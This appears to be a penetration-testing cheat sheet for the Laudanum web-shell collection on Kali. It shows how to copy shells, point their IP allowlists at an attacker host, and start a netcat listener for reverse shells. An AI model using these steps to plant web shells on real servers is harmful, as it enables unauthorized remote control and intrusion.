# Introduction

+ Laudanum is a collection of ready-made, injectable penetration test web shells in a single place.
+ Shells cover ASP, ASPX, Java (JSP), PHP, and include utilities like SQL queries, proxies, and file browsers.
+ Files live in `/usr/share/laudanum/` on Kali and are copied to a target web root once you have upload access.
+ Unlike exploit-generated shells, these are prebuilt and require you to edit per-target IPs before use.

# Commands

1. **Browse the collection of available shells:**
```bash
$ ls /usr/share/laudanum/
$ ls /usr/share/laudanum/php/
```
+ Contents includes `php`, `asp`, `aspx`, `coldfusion`, `java`, `wordpress`, and more.

2. **Copy a shell to a workspace and edit the target entry:**
```bash
$ cp /usr/share/laudanum/aspx/shell.aspx /tmp/shell.aspx
$ sed -i 's/127.0.0.1/192.168.1.10/' /tmp/shell.aspx
```
+ Many shells include an IP allowlist restricting who can use them — edit it to your IP.

3. **Use the PHP shell variant with an IP filter:**
```bash
$ cp /usr/share/laudanum/php/shell.php /tmp/cmd.php
```
+ Open it and confirm the `$allowedIps` value matches your attacker host.

4. **Run Laudanum with the built-in console helper (optional):**
```bash
$ laudanum
```
+ A text helper that opens a browser to the folder, or you can browse manually.

5. **Set up a listener if you chose a reverse-only variant:**
```bash
$ nc -lvnp 4444
```

## Options

+ Each language folder contains shells like `shell.*`, `cmd.*`, `browser.*`, `proxy.*`.
+ IP allowlist: change the `SAFEBYTES`/`allowedIps` variable to your test host before upload.
+ ASP/JSP shells drop into IIS/Tomcat contexts; ensure the app pool user can read/execute them.
+ There are dedicated shells for WordPress, JBoss, Tomcat, and Lotus in their subfolders.

## Notes

+ Authorization: dropping Laudanum web shells is an attack action — only on explicitly authorized systems.
+ Pre-installed on Kali at `/usr/share/laudanum/`; no package to install.
+ Arch: `yay -S laudanum` from the AUR or clone it from ` github.com/tennc/laudanum`.
+ Always update the IP allowlist — otherwise the shell may refuse your connection or be accessible to anyone.
+ Many shells require the web server user to have read+execute; check file permissions post-upload.
